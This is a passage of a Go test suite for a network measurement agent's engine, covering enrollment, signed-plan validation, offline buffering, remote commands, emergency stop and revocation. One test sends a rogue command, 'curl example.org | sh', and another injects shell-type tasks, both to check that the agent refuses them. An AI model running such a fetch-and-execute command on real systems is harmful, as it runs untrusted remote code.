package engine_test

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"fmt"
	"log/slog"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tjorvenhu/netpulse/agent/internal/config"
	"github.com/tjorvenhu/netpulse/agent/internal/engine"
	_ "github.com/tjorvenhu/netpulse/agent/internal/modules/all"
	"github.com/tjorvenhu/netpulse/agent/internal/modules/modtest"
	"github.com/tjorvenhu/netpulse/agent/internal/state"
	"github.com/tjorvenhu/netpulse/agent/internal/testcontroller"
	"github.com/tjorvenhu/netpulse/protocol"
)

type syncBuffer struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (s *syncBuffer) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.Write(p)
}

func (s *syncBuffer) String() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.String()
}

type agent struct {
	t      *testing.T
	eng    *engine.Engine
	cancel context.CancelFunc
	done   chan struct{}
	logs   *syncBuffer
	once   sync.Once
}

type setup struct {
	flags map[string]string
	knobs func(*engine.TestKnobs)
	// version of the agent build, default 0.0.0-test.
	version string
	update  engine.UpdateOptions
	// runErr receives the error of Run instead of failing the test.
	runErr chan error
	// http is the client for the controller, nil for the default.
	http *http.Client
}

// names resolve to loopback in these tests; the Guard exempts 127.0.0.0/8.
var testNames = map[string][]string{
	"one.netpulse-agent-test.org": {"127.0.0.1"},
	"two.netpulse-agent-test.org": {"127.0.0.1"},
}

func startAgent(t *testing.T, ctl *testcontroller.Controller, dir string, s setup) *agent {
	t.Helper()
	flags := map[string]string{
		"CONTROLLER": ctl.URL, "ALLOW_INSECURE_CONTROLLER": "1", "STATE_DIR": dir,
		"ALLOW_PRIVATE_CIDRS": "127.0.0.0/8", "ALLOW_LOOPBACK": "1",
	}
	for k, v := range s.flags {
		flags[k] = v
	}
	cfg, err := config.Load(config.Input{Flags: flags, File: emptyFile(t)})
	if err != nil {
		t.Fatalf("config: %v", err)
	}
	logs := &syncBuffer{}
	knobs := engine.TestKnobs{
		HeartbeatInterval: 40 * time.Millisecond, FlushInterval: 40 * time.Millisecond,
		BackoffBase: 20 * time.Millisecond, BackoffMax: 80 * time.Millisecond, BackoffMin: 10 * time.Millisecond,
		PlanRetry: 100 * time.Millisecond, SaveInterval: 50 * time.Millisecond,
		MinTaskIntervalSec: 1,
		Phase:              func(string, time.Duration) time.Duration { return 0 },
		GuardLookup:        modtest.Lookup(testNames),
		HasRoute:           func(v int) bool { return v == 4 },
		AnchorAnyPort:      true,
	}
	if s.knobs != nil {
		s.knobs(&knobs)
	}
	version := s.version
	if version == "" {
		version = "0.0.0-test"
	}
	eng, err := engine.New(engine.Options{
		Config: cfg, Version: version, Commit: "test",
		Logger: slog.New(slog.NewTextHandler(logs, &slog.HandlerOptions{Level: slog.LevelDebug})),
		Test:   knobs, Update: s.update, HTTP: s.http,
	})
	if err != nil {
		t.Fatalf("engine.New: %v", err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	a := &agent{t: t, eng: eng, cancel: cancel, done: make(chan struct{}), logs: logs}
	go func() {
		defer close(a.done)
		err := eng.Run(ctx)
		if s.runErr != nil {
			s.runErr <- err
		} else if err != nil {
			t.Errorf("Run: %v", err)
		}
	}()
	t.Cleanup(func() {
		a.stop()
		if t.Failed() {
			t.Logf("agent log:\n%s", logs.String())
		}
	})
	return a
}

func emptyFile(t *testing.T) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "agent.conf")
	if err := os.WriteFile(path, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

func (a *agent) stop() {
	a.once.Do(func() {
		a.cancel()
		select {
		case <-a.done:
		case <-time.After(15 * time.Second):
			a.t.Errorf("the agent did not stop within 15 s")
		}
		if err := a.eng.Close(); err != nil {
			a.t.Errorf("Close: %v", err)
		}
	})
}

func waitFor(t *testing.T, what string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(15 * time.Second)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for: %s", what)
}

// node waits for the single enrolled node and returns its ID.
func node(t *testing.T, ctl *testcontroller.Controller) string {
	t.Helper()
	waitFor(t, "enrollment", func() bool { return len(ctl.NodeIDs()) >= 1 })
	return ctl.NodeIDs()[0]
}

func lastHeartbeat(ctl *testcontroller.Controller, id string) protocol.HeartbeatRequest {
	n := ctl.Node(id)
	if n == nil || len(n.Heartbeats) == 0 {
		return protocol.HeartbeatRequest{}
	}
	return n.Heartbeats[len(n.Heartbeats)-1]
}

// waitHeartbeat waits for a heartbeat that arrives from now on and matches.
func waitHeartbeat(t *testing.T, ctl *testcontroller.Controller, id, what string, match func(protocol.HeartbeatRequest) bool) protocol.HeartbeatRequest {
	t.Helper()
	from := len(ctl.Node(id).Heartbeats)
	var hit protocol.HeartbeatRequest
	waitFor(t, "heartbeat with "+what, func() bool {
		hbs := ctl.Node(id).Heartbeats
		for _, hb := range hbs[min(from, len(hbs)):] {
			if match(hb) {
				hit = hb
				return true
			}
		}
		return false
	})
	return hit
}

func tcpTask(id string, l *modtest.Listener) protocol.Task {
	return protocol.Task{
		ID: id, Type: protocol.TypeTCP, ConfigVersion: 1, IntervalSec: 1, TimeoutMs: 2000, Bucket: "regional",
		// The port list of the protocol does not contain random test
		// ports; anchors are exempt from it.
		Target: protocol.Target{ID: "target-" + id, Host: "127.0.0.1", Port: l.Port(), Category: "anchor", Anchor: true},
	}
}

func resultsOf(ctl *testcontroller.Controller, id, taskID string) []protocol.Result {
	var out []protocol.Result
	for _, r := range ctl.Node(id).Results {
		if r.TaskID == taskID {
			out = append(out, r)
		}
	}
	return out
}

func TestEnrollHeartbeatMeasureUpload(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	a := startAgent(t, ctl, t.TempDir(), setup{})
	id := node(t, ctl)

	waitFor(t, "two heartbeats", func() bool { return len(ctl.Node(id).Heartbeats) >= 2 })
	n := ctl.Node(id)
	if n.PublicKey != a.eng.Identity().PublicKeyB64() || n.Enrollments != 1 {
		t.Fatalf("node record: key match %v, enrollments %d", n.PublicKey == a.eng.Identity().PublicKeyB64(), n.Enrollments)
	}
	if e := n.Enroll; e.Agent.Version != "0.0.0-test" || e.Agent.OS == "" || e.Agent.Arch == "" || e.Agent.Profile != protocol.ProfileBalanced ||
		len(e.Capabilities.Types) == 0 || !e.Capabilities.IPv4 || e.Capabilities.CPUCores < 1 || e.LocalLimits.MaxConcurrent != 16 {
		t.Errorf("enrollment request = %+v", e)
	}
	first, second := n.Heartbeats[0], n.Heartbeats[1]
	if first.Capabilities == nil || first.LocalLimits == nil || first.CapabilitiesHash == "" {
		t.Fatalf("the first heartbeat must carry capabilities and limits: %+v", first)
	}
	if got := first.LocalLimits.PolicyOverrides; len(got) != 1 || got[0] != "127.0.0.0/8" {
		t.Errorf("policy overrides reported = %v", got)
	}
	if second.Capabilities != nil || second.LocalLimits != nil || second.CapabilitiesHash != first.CapabilitiesHash {
		t.Errorf("an unchanged node must not repeat its capabilities: %+v", second)
	}
	if first.State != "running" || first.PlanVersion != "" || first.Agent.Version != "0.0.0-test" {
		t.Errorf("first heartbeat = %+v", first)
	}
	if !strings.Contains(a.logs.String(), "ADDRESS POLICY EXEMPTIONS ARE ACTIVE") {
		t.Error("policy exemptions were not announced in the log")
	}

	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target), tcpTask("b", target)}})
	waitFor(t, "results of both tasks", func() bool {
		return len(resultsOf(ctl, id, "a")) >= 2 && len(resultsOf(ctl, id, "b")) >= 2
	})
	seen := map[string]bool{}
	for _, r := range ctl.Node(id).Results {
		if seen[r.ID] {
			t.Errorf("result %s stored twice", r.ID)
		}
		seen[r.ID] = true
		if !r.Success || r.Type != protocol.TypeTCP || r.TCP == nil || r.TCP.Port != target.Port() || r.ResolvedIP != "127.0.0.1" ||
			r.IPVersion != 4 || r.Target != "target-"+r.TaskID || r.StartedAt.IsZero() || r.ScheduledAt.IsZero() {
			t.Errorf("result = %+v", r)
		}
		if d := time.Since(r.StartedAt); d < -5*time.Second || d > time.Minute {
			t.Errorf("started_at is %v away from now", d)
		}
	}
	hb := waitHeartbeat(t, ctl, id, "plan v1 and counters", func(hb protocol.HeartbeatRequest) bool {
		return hb.PlanVersion == "v1" && hb.Metrics.MeasurementsOK >= 4
	})
	m := hb.Metrics
	if m.MemoryRSSMB <= 0 || m.Goroutines <= 0 || m.MeasurementsTotal < m.MeasurementsOK || m.MeasurementsFail != 0 ||
		m.TrafficBytesHour <= 0 || m.TrafficBytesMonth < m.TrafficBytesHour || m.ClockOffsetMs == nil || m.RestartCount != 0 || m.LastError != "" {
		t.Errorf("metrics = %+v", m)
	}
	if target.Accepted.Load() < 4 {
		t.Errorf("target saw %d connections", target.Accepted.Load())
	}
}

func TestRestartKeepsIdentityAndPlan(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	dir := t.TempDir()
	a := startAgent(t, ctl, dir, setup{})
	id := node(t, ctl)
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
	waitFor(t, "a result", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })
	key := a.eng.Identity().PublicKeyB64()
	keyFile, err := os.ReadFile(filepath.Join(dir, "identity.pem"))
	if err != nil {
		t.Fatal(err)
	}
	a.stop()

	// While the agent is down the controller goes away. The restarted
	// agent must measure from its cached plan without it.
	ctl.SetFail(testcontroller.FailDrop, 0)
	before := len(ctl.Node(id).Results)
	b := startAgent(t, ctl, dir, setup{})
	if b.eng.Identity().PublicKeyB64() != key {
		t.Fatal("the restart created a new key")
	}
	waitFor(t, "measurements from the cached plan while the controller is down", func() bool { return b.eng.QueueLen() >= 2 })
	if got := len(ctl.Node(id).Results); got != before {
		t.Fatalf("results reached a controller that drops every connection: %d -> %d", before, got)
	}
	ctl.SetFail(testcontroller.FailNone, 0)
	waitFor(t, "buffered results after the controller is back", func() bool { return len(ctl.Node(id).Results) >= before+2 })

	n := ctl.Node(id)
	if len(ctl.NodeIDs()) != 1 || n.Enrollments != 1 {
		t.Errorf("after the restart: %d nodes, %d enrollments; want 1 and 1", len(ctl.NodeIDs()), n.Enrollments)
	}
	hb := waitHeartbeat(t, ctl, id, "restart count", func(hb protocol.HeartbeatRequest) bool { return hb.Metrics.RestartCount == 1 })
	if hb.Capabilities == nil && lastHeartbeat(ctl, id).CapabilitiesHash == "" {
		t.Error("no capabilities hash after the restart")
	}
	if after, _ := os.ReadFile(filepath.Join(dir, "identity.pem")); !bytes.Equal(after, keyFile) {
		t.Error("the key file changed across the restart")
	}
	if st := b.eng.Snapshot(); st.NodeID != id || st.RestartCount != 1 || len(st.ControllerKeys) != 1 {
		t.Errorf("state = %+v", st)
	}
}

func TestOfflineBufferingSurvivesRestartAndLostAcks(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	dir := t.TempDir()
	a := startAgent(t, ctl, dir, setup{})
	id := node(t, ctl)
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target), tcpTask("b", target)}})
	waitFor(t, "first results", func() bool { return len(ctl.Node(id).Results) >= 2 })

	// Outage: results pile up in the agent.
	ctl.SetFail(testcontroller.FailUnavailable, 0)
	waitFor(t, "buffered results", func() bool { return a.eng.QueueLen() >= 4 })
	uploadedBefore := len(ctl.Node(id).Results)
	buffered := a.eng.QueueLen()
	a.stop()

	// The buffer is on disk: a restart during the outage loses nothing.
	entries, err := os.ReadDir(filepath.Join(dir, "queue"))
	if err != nil || len(entries) == 0 {
		t.Fatalf("no queue segments on disk after shutdown: %v %v", entries, err)
	}
	b := startAgent(t, ctl, dir, setup{})
	if got := b.eng.QueueLen(); got < buffered {
		t.Fatalf("queue after restart holds %d results, had %d", got, buffered)
	}
	hbCount := len(ctl.Node(id).Heartbeats)
	time.Sleep(300 * time.Millisecond)
	if got := len(ctl.Node(id).Heartbeats); got != hbCount {
		t.Fatalf("heartbeats were accepted during the outage")
	}

	// The controller comes back but loses the first two acknowledgements:
	// the agent resends, the controller recognises the result IDs.
	ctl.DropResultAcks(2)
	ctl.SetFail(testcontroller.FailNone, 0)
	waitFor(t, "all buffered results", func() bool {
		return len(ctl.Node(id).Results) >= uploadedBefore+buffered && ctl.Node(id).Duplicates > 0
	})
	n := ctl.Node(id)
	ids := map[string]bool{}
	for _, r := range n.Results {
		if ids[r.ID] {
			t.Fatalf("result %s was stored twice", r.ID)
		}
		ids[r.ID] = true
	}
	hb := waitHeartbeat(t, ctl, id, "an empty queue", func(hb protocol.HeartbeatRequest) bool { return hb.Metrics.QueueResults <= 2 })
	if hb.Metrics.QueueDropped != 0 {
		t.Errorf("results were dropped: %d", hb.Metrics.QueueDropped)
	}
}

func TestClockSkewRecovery(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	// Inside the bound of the offset (client.DefaultMaxOffset); beyond it
	// see TestOperatorRaisesTheClockBound.
	ctl.ShiftClock(7 * time.Minute)
	target := modtest.Listen(t, nil)
	a := startAgent(t, ctl, t.TempDir(), setup{})
	id := node(t, ctl)
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
	waitFor(t, "a result", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })

	if got := ctl.Refused("clock_skew"); got != 1 {
		t.Errorf("clock_skew answers = %d, want exactly the one that revealed the offset", got)
	}
	hb := lastHeartbeat(ctl, id)
	if hb.Metrics.ClockOffsetMs == nil || *hb.Metrics.ClockOffsetMs < 6*60*1000 || *hb.Metrics.ClockOffsetMs > 8*60*1000 {
		t.Errorf("reported clock offset = %v", hb.Metrics.ClockOffsetMs)
	}
	// Result timestamps are on the controller's clock.
	r := resultsOf(ctl, id, "a")[0]
	if d := ctl.Now().Sub(r.StartedAt); d < -5*time.Second || d > 30*time.Second {
		t.Errorf("started_at is %v away from controller time", d)
	}
	// The controller's clock jumps while the agent runs.
	ctl.ShiftClock(-8 * time.Minute)
	waitHeartbeat(t, ctl, id, "the new offset", func(hb protocol.HeartbeatRequest) bool {
		return hb.Metrics.ClockOffsetMs != nil && *hb.Metrics.ClockOffsetMs < -7*60*1000
	})
	// The offset is persisted for the next start.
	waitFor(t, "persisted offset", func() bool { st := a.eng.Snapshot(); return st.ClockOffsetKnown })
}

func TestPlanRejection(t *testing.T) {
	t.Parallel()
	_, otherKey, _ := ed25519.GenerateKey(rand.Reader)
	tests := []struct {
		name string
		bad  func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan
		want string
	}{
		{"tampered after signing", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			sp := ctl.Sign(p)
			sp.Plan = bytes.Replace(sp.Plan, []byte(`"interval_sec":1`), []byte(`"interval_sec":2`), 1)
			return sp
		}, "bad signature"},
		{"signed with another key", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			return testcontroller.SignWith(otherKey, ctl.KeyID, p)
		}, "bad signature"},
		{"key id that is not pinned", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			return testcontroller.SignWith(otherKey, "rogue-key", p)
		}, "not pinned"},
		{"issued for another node", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			p.NodeID = "0192f0c0-0000-7000-8000-00000000ffff"
			return ctl.Sign(p)
		}, "another node"},
		{"expired", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			p.IssuedAt, p.ExpiresAt = time.Now().Add(-2*time.Hour), time.Now().Add(-time.Hour)
			return ctl.Sign(p)
		}, "expired"},
		{"valid for longer than the protocol allows", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			p.ExpiresAt = p.IssuedAt.Add(protocol.MaxPlanValidity + time.Minute)
			return ctl.Sign(p)
		}, "validity"},
		{"more tasks than the protocol allows", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			for i := 0; i <= protocol.MaxPlanTasks; i++ {
				tk := p.Tasks[0]
				tk.ID = fmt.Sprintf("flood-%d", i)
				p.Tasks = append(p.Tasks, tk)
			}
			return ctl.Sign(p)
		}, "too many tasks"},
		{"older than the plan in effect", func(ctl *testcontroller.Controller, id string, p protocol.Plan) protocol.SignedPlan {
			p.IssuedAt = time.Now().Add(-time.Hour)
			return ctl.Sign(p)
		}, "older than"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			ctl := testcontroller.New()
			defer ctl.Close()
			good, forbidden := modtest.Listen(t, nil), modtest.Listen(t, nil)
			startAgent(t, ctl, t.TempDir(), setup{})
			id := node(t, ctl)
			ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", good)}})
			waitFor(t, "results of the good plan", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })

			now := time.Now().UTC()
			bad := protocol.Plan{Version: "v2", NodeID: id, IssuedAt: now, ExpiresAt: now.Add(time.Hour),
				Tasks: []protocol.Task{tcpTask("evil", forbidden)}}
			fetches := ctl.Node(id).PlanFetches
			ctl.SetSignedPlan(id, "v2", tc.bad(ctl, id, bad))
			// The agent fetches the plan, refuses it, and tries again later.
			waitFor(t, "two fetches of the bad plan", func() bool { return ctl.Node(id).PlanFetches >= fetches+2 })
			hb := waitHeartbeat(t, ctl, id, "the refusal", func(hb protocol.HeartbeatRequest) bool {
				return strings.Contains(hb.Metrics.LastError, "plan refused")
			})
			if !strings.Contains(hb.Metrics.LastError, tc.want) {
				t.Errorf("last_error = %q, want it to name %q", hb.Metrics.LastError, tc.want)
			}
			if hb.PlanVersion != "v1" {
				t.Errorf("plan version in effect = %q, want v1", hb.PlanVersion)
			}
			// The plan in effect keeps running; nothing of the refused
			// plan was executed.
			count := len(resultsOf(ctl, id, "a"))
			waitFor(t, "the good plan keeps running", func() bool { return len(resultsOf(ctl, id, "a")) > count })
			if n := forbidden.Accepted.Load(); n != 0 {
				t.Fatalf("a task of the refused plan ran %d times", n)
			}
			if len(resultsOf(ctl, id, "evil")) != 0 {
				t.Fatal("results for a task of the refused plan")
			}

			// A proper plan is accepted afterwards.
			ctl.SetPlan(id, protocol.Plan{Version: "v3", Tasks: []protocol.Task{tcpTask("c", forbidden)}})
			waitFor(t, "the next good plan", func() bool { return len(resultsOf(ctl, id, "c")) >= 1 })
		})
	}
}

func TestInvalidTasksAreDroppedOneByOne(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	startAgent(t, ctl, t.TempDir(), setup{flags: map[string]string{"DENIED_CATEGORIES": "gambling"}})
	id := node(t, ctl)

	good := tcpTask("good", target)
	badPort := tcpTask("bad-port", target)
	badPort.Target.Anchor = false // a random port on a non-anchor: not on the port list
	unknownField := tcpTask("unknown-field", target)
	unknownField.Params = []byte(`{"command":"id"}`)
	shell := tcpTask("shell", target)
	shell.Type = "shell"
	throughput := tcpTask("throughput", target)
	throughput.Type = protocol.TypeThroughput
	denied := tcpTask("denied", target)
	denied.Target.Category = "gambling"
	future := tcpTask("future", target)
	future.ConfigVersion = 7
	private := tcpTask("private", target)
	private.Target.Host = "10.1.2.3"
	job := protocol.Job{ID: "late-job", Type: protocol.TypeTCP, ConfigVersion: 1, Target: good.Target,
		NotBefore: time.Now().Add(-time.Hour), NotAfter: time.Now().Add(-time.Minute)}
	okJob := protocol.Job{ID: "ok-job", Type: protocol.TypeTCP, ConfigVersion: 1, Target: good.Target, TimeoutMs: 2000,
		NotBefore: time.Now().Add(-time.Minute), NotAfter: time.Now().Add(time.Minute)}

	ctl.SetPlan(id, protocol.Plan{Version: "v1",
		Tasks: []protocol.Task{badPort, unknownField, good, shell, throughput, denied, future, private},
		Jobs:  []protocol.Job{job, okJob}})
	want := map[string]protocol.ErrorClass{
		"bad-port": protocol.ErrInvalidParams, "unknown-field": protocol.ErrInvalidParams,
		"shell": protocol.ErrUnsupported, "throughput": protocol.ErrLocalLimit, "denied": protocol.ErrLocalLimit,
		"future": protocol.ErrUnsupported, "private": protocol.ErrBlockedByPolicy,
		"late-job": protocol.ErrExpired,
	}
	byID := func() map[string][]protocol.Result {
		out := map[string][]protocol.Result{}
		for _, r := range ctl.Node(id).Results {
			out[r.TaskID+r.JobID] = append(out[r.TaskID+r.JobID], r)
		}
		return out
	}
	waitFor(t, "reports for every refused entry and results of the good ones", func() bool {
		got := byID()
		for name := range want {
			if len(got[name]) == 0 {
				return false
			}
		}
		return len(got["good"]) >= 3 && len(got["ok-job"]) >= 1
	})
	got := byID()
	for name, class := range want {
		rs := got[name]
		if len(rs) != 1 {
			t.Errorf("%s: %d reports, want exactly one", name, len(rs))
		}
		if rs[0].ErrorClass != class || rs[0].Success || rs[0].ErrorDetail == "" {
			t.Errorf("%s: %+v, want class %s", name, rs[0], class)
		}
	}
	if r := got["ok-job"]; len(r) != 1 || !r[0].Success || r[0].JobID != "ok-job" {
		t.Errorf("job results = %+v", r)
	}
	for _, r := range got["good"] {
		if !r.Success {
			t.Errorf("good task failed: %+v", r)
		}
	}
}

func TestCommands(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	dir := t.TempDir()
	a := startAgent(t, ctl, dir, setup{})
	id := node(t, ctl)
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
	waitFor(t, "a result", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })

	acked := func(cmd string) bool {
		for _, got := range ctl.Node(id).Acked {
			if got == cmd {
				return true
			}
		}
		return false
	}
	// quiet reports whether no connection reaches the target for a while.
	quiet := func() bool {
		time.Sleep(1200 * time.Millisecond) // one interval, with margin
		before := target.Accepted.Load()
		time.Sleep(1500 * time.Millisecond)
		return target.Accepted.Load() == before
	}

	t.Log("pause")
	pause := ctl.Command(id, protocol.CmdPause, "maintenance")
	waitFor(t, "ack of pause", func() bool { return acked(pause) })
	waitHeartbeat(t, ctl, id, "state paused_remote", func(hb protocol.HeartbeatRequest) bool { return hb.State == "paused_remote" })
	if !quiet() {
		t.Error("measurements continued while paused")
	}

	t.Log("resume")
	resume := ctl.Command(id, protocol.CmdResume, "")
	waitFor(t, "ack of resume", func() bool { return acked(resume) })
	n := len(resultsOf(ctl, id, "a"))
	waitFor(t, "results after resume", func() bool { return len(resultsOf(ctl, id, "a")) > n })
	waitHeartbeat(t, ctl, id, "state running", func(hb protocol.HeartbeatRequest) bool { return hb.State == "running" })

	t.Log("refresh_plan")
	fetches := ctl.Node(id).PlanFetches
	refresh := ctl.Command(id, protocol.CmdRefreshPlan, "")
	waitFor(t, "ack of refresh_plan and a fetch", func() bool { return acked(refresh) && ctl.Node(id).PlanFetches > fetches })

	t.Log("report_capabilities")
	report := ctl.Command(id, protocol.CmdReportCaps, "")
	waitHeartbeat(t, ctl, id, "capabilities", func(hb protocol.HeartbeatRequest) bool { return hb.Capabilities != nil && hb.LocalLimits != nil })
	waitFor(t, "ack of report_capabilities", func() bool { return acked(report) })

	t.Log("a command outside the vocabulary")
	rogue := ctl.Command(id, protocol.CommandType("exec"), "curl example.org | sh")
	time.Sleep(400 * time.Millisecond)
	if acked(rogue) {
		t.Error("an unknown command was acknowledged")
	}
	if !strings.Contains(a.logs.String(), "unknown command ignored") {
		t.Error("the unknown command left no trace in the log")
	}

	t.Log("emergency_stop")
	stop := ctl.Command(id, protocol.CmdEmergencyStop, "abuse report")
	waitFor(t, "ack of emergency_stop", func() bool { return acked(stop) })
	waitHeartbeat(t, ctl, id, "state stopped without a plan", func(hb protocol.HeartbeatRequest) bool {
		return hb.State == "stopped" && hb.PlanVersion == ""
	})
	if _, err := os.Stat(filepath.Join(dir, "plan.json")); !os.IsNotExist(err) {
		t.Errorf("the plan cache survived the emergency stop: %v", err)
	}
	if !quiet() {
		t.Error("measurements continued after the emergency stop")
	}
	fetches = ctl.Node(id).PlanFetches
	time.Sleep(300 * time.Millisecond)
	if got := ctl.Node(id).PlanFetches; got != fetches {
		t.Error("the plan was fetched while stopped")
	}

	t.Log("the stop survives a restart")
	a.stop()
	b := startAgent(t, ctl, dir, setup{})
	waitHeartbeat(t, ctl, id, "state stopped after restart", func(hb protocol.HeartbeatRequest) bool { return hb.State == "stopped" })
	if !quiet() {
		t.Error("measurements resumed by a restart after an emergency stop")
	}

	t.Log("resume after the stop")
	resume2 := ctl.Command(id, protocol.CmdResume, "")
	waitFor(t, "ack of the second resume", func() bool { return acked(resume2) })
	n = len(resultsOf(ctl, id, "a"))
	waitFor(t, "results after the stop was lifted", func() bool { return len(resultsOf(ctl, id, "a")) > n })

	// Every command was acknowledged exactly once and applied once.
	counts := map[string]int{}
	for _, c := range ctl.Node(id).Acked {
		counts[c]++
	}
	for _, c := range []string{pause, resume, refresh, report, stop, resume2} {
		if counts[c] != 1 {
			t.Errorf("command %s acknowledged %d times", c, counts[c])
		}
	}
	if got := strings.Count(a.logs.String()+b.logs.String(), "command applied"); got != 6 {
		t.Errorf("%d commands applied, want 6", got)
	}
	if st := b.eng.Snapshot(); len(st.PendingAcks) != 0 || st.Mode != state.ModeRunning {
		t.Errorf("state = mode %q, pending %v", st.Mode, st.PendingAcks)
	}
}

func TestLocalPause(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	startAgent(t, ctl, t.TempDir(), setup{flags: map[string]string{"PAUSED": "1"}})
	id := node(t, ctl)
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
	waitHeartbeat(t, ctl, id, "plan v1 while paused locally", func(hb protocol.HeartbeatRequest) bool {
		return hb.State == "paused_local" && hb.PlanVersion == "v1"
	})
	// The controller cannot lift a pause the operator set.
	resume := ctl.Command(id, protocol.CmdResume, "")
	waitFor(t, "ack of resume", func() bool {
		for _, c := range ctl.Node(id).Acked {
			if c == resume {
				return true
			}
		}
		return false
	})
	time.Sleep(2500 * time.Millisecond)
	if n := target.Accepted.Load(); n != 0 {
		t.Errorf("%d measurements although the operator paused the node", n)
	}
	if hb := lastHeartbeat(ctl, id); hb.State != "paused_local" {
		t.Errorf("state = %q", hb.State)
	}
}

func TestRevoked(t *testing.T) {
	t.Parallel()
	for _, how := range []string{"command", "error code"} {
		t.Run(how, func(t *testing.T) {
			t.Parallel()
			ctl := testcontroller.New()
			defer ctl.Close()
			target := modtest.Listen(t, nil)
			dir := t.TempDir()
			a := startAgent(t, ctl, dir, setup{})
			id := node(t, ctl)
			ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
			waitFor(t, "a result", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })

			if how == "command" {
				ctl.Command(id, protocol.CmdRevoked, "key compromised")
			} else {
				ctl.Revoke(id)
			}
			waitFor(t, "revocation recorded", func() bool { return a.eng.Snapshot().Revoked })

			// Nothing more: no measurements, no requests of any kind.
			time.Sleep(1200 * time.Millisecond)
			requests := func() int {
				return ctl.Requests(protocol.PathHeartbeat) + ctl.Requests(protocol.PathResults) +
					ctl.Requests(protocol.PathPlan) + ctl.Requests(protocol.PathEnroll)
			}
			reqs, conns := requests(), target.Accepted.Load()
			time.Sleep(1500 * time.Millisecond)
			if got := requests(); got != reqs {
				t.Errorf("the revoked agent kept talking to the controller: %d -> %d requests", reqs, got)
			}
			if got := target.Accepted.Load(); got != conns {
				t.Errorf("the revoked agent kept measuring: %d -> %d", conns, got)
			}
			if _, err := os.Stat(filepath.Join(dir, "plan.json")); !os.IsNotExist(err) {
				t.Errorf("plan cache still present: %v", err)
			}

			// Permanent: a restart changes nothing, and the agent does
			// not try to enroll again.
			a.stop()
			b := startAgent(t, ctl, dir, setup{})
			time.Sleep(1500 * time.Millisecond)
			if got := requests(); got != reqs {
				t.Errorf("the restarted agent contacted the controller: %d -> %d requests", reqs, got)
			}
			if got := target.Accepted.Load(); got != conns {
				t.Errorf("the restarted agent measured: %d -> %d", conns, got)
			}
			if st := b.eng.Snapshot(); !st.Revoked || st.RevokedAt.IsZero() {
				t.Errorf("state after restart = %+v", st)
			}
			if !strings.Contains(b.logs.String(), "revoked") {
				t.Error("the log does not say why the agent is idle")
			}
		})
	}
}

func TestUnknownNodeEnrollsAgainWithTheSameKey(t *testing.T) {
	t.Parallel()
	ctl := testcontroller.New()
	defer ctl.Close()
	target := modtest.Listen(t, nil)
	dir := t.TempDir()
	a := startAgent(t, ctl, dir, setup{})
	id := node(t, ctl)
	key := a.eng.Identity().PublicKeyB64()
	ctl.SetPlan(id, protocol.Plan{Version: "v1", Tasks: []protocol.Task{tcpTask("a", target)}})
	waitFor(t, "a result", func() bool { return len(resultsOf(ctl, id, "a")) >= 1 })

	// The controller loses the node, and when the node comes back it
	// announces different signing keys: the enrollment answer does not
	// replace the pin. (The key list endpoint may add a key next to the
	// pinned ones, see TestControllerKeyRotation.)
	_, rogue, _ := ed25519.GenerateKey(rand.Reader)
	ctl.SetEnrollKeys([]protocol.ControllerKey{{KeyID: "rogue", PublicKey: protocol.EncodePublicKey(rogue.Public().(ed25519.PublicKey))}})
	ctl.Forget(id)
	waitFor(t, "enrollment under a new node id", func() bool {
		n := ctl.NodeByKey(key)
